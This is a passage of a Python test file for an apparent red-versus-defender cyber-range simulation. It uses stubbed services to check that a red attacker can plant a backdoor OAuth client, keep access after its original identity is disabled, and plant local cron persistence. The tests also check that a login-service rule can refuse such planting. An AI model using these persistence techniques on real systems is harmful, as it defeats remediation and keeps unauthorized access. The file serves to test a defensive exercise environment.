                                      "token_url": "https://10.70.0.9:8081/realms/duelswarm/protocol/"
                                                   "openid-connect/token", "scopes": []}})
    rp5 = tp5["persist_identity"](handle="h1")
    assert not rp5["planted"], ("rule 5 on: an ordinary identity is refused", rp5)
    assert [e for e in log_p5.entries() if e["action"] == "red.persist_identity"][-1]["data"]["outcome"] \
        == "refused", "rule 5 on: the login service refuses the create (a recorded bare no)"

    # ── RB5: return through persistence — red plants a backdoor, the defender disables red's original
    #    identity, red PRESENTS the backdoor and comes back (the defender's return measure, owned by the
    #    other chat, reads this; here we prove the red MECHANISM works). ──
    inv = {"orig": {"client_id": "portal-app", "secret": "sek_orig_aaaaaaaaaaaaaaaaaa",
                    "token_url": "https://10.70.0.9:8081/realms/duelswarm/protocol/openid-connect/token",
                    "scopes": ["tickets.read"]}}
    disabled = set()

    def _stub_return(url, method, headers, body):
        if url.endswith("/token"):
            form = dict(p.split("=", 1) for p in body.split("&") if "=" in p)
            cid = form.get("client_id", "")
            if cid in disabled:
                return 403, "no\n"                          # a defender-disabled identity gets no token
            if cid == "portal-app" and form.get("client_secret", "").startswith("sek_"):
                return 200, json.dumps({"access_token": "jwt.tickets"})
            if cid == "artex-backdoor":                     # the planted backdoor still works
                return 200, json.dumps({"access_token": "jwt.tickets"})
            return 403, "no\n"
        if url.endswith("/clients"):
            return ((201, json.dumps({"id": "bd"})) if headers.get("Authorization", "").startswith("Bearer jwt.")
                    else (403, "no\n"))
        if url.endswith("/records"):
            return ((200, json.dumps({"service": "tickets", "ids": [1, 2]}))
                    if "Bearer jwt.tickets" in headers.get("Authorization", "") else (403, "no\n"))
        return 404, ""
    log_ret = EventLog(d / "ret.jsonl")
    tret = make_service_identity_tools(log_ret, Gate([SVC_TICKETS, "10.70.0.9"], log_ret),
                                       http_fn=_stub_return, held_identities=inv,
                                       on_plant=lambda b: inv.setdefault(b["handle"], b))
    assert tret["present_identity"](target=SVC_TICKETS, handle="orig")["accepted"], "red reads with its identity"
    _pr = tret["persist_identity"](handle="orig")
    assert _pr["planted"], _pr
    _bd = _pr["backdoor_handle"]
    assert _bd in inv, "the planted backdoor is held in red's private inventory"
    disabled.add("portal-app")                              # the defender disables red's original identity
    assert not tret["present_identity"](target=SVC_TICKETS, handle="orig")["accepted"], \
        "the disabled identity can no longer present"
    _back = tret["present_identity"](target=SVC_TICKETS, handle=_bd)
    assert _back["accepted"], ("return: red presents the planted backdoor and comes back", _back)

    # ── RB5: local root persistence through the earned channel ──
    from swarm import live_postex as _lp
    plant_log = EventLog(d / "rb5local.jsonl")
    planted = _lp.plant_local_persistence(lambda cmd: "planted\n", plant_log, host="entry", kind="cron")
    assert planted["planted"] and planted["kind"] == "cron", planted
    _le = [e for e in plant_log.entries() if e["action"] == "red.persist_local"][-1]
    assert _le["data"]["planted"] and _le["data"]["fidelity"] == "real", _le

    print("identity tools ok (M5.3/M5.4: oauth_auth earns a token for an authorized scope -> graph_call "
          "reaches the crown; an UNAUTHORIZED scope is gate.block'd exactly as an out-of-scope host; "
          "graph_call with no held token is blocked | RB1: on the incident layout present_identity sends "
          "a REAL grant+Bearer request, the SERVICE decides accept/bare-no, the engine mediates level 0 "
          "only (no gate.oauth_check), and red's log stays map-blind — service IP + opaque handle | RB4: "
          "forge_session reaches the DB with a harvested identity, the DATABASE decides (rule 4) | RB5: "
          "persist_identity asks the login service to create a lasting identity, the SERVICE decides "
          "(rule 5 off=planted, on=refused); plant_local_persistence writes a real artifact via the "
          "earned channel — all map-blind)")
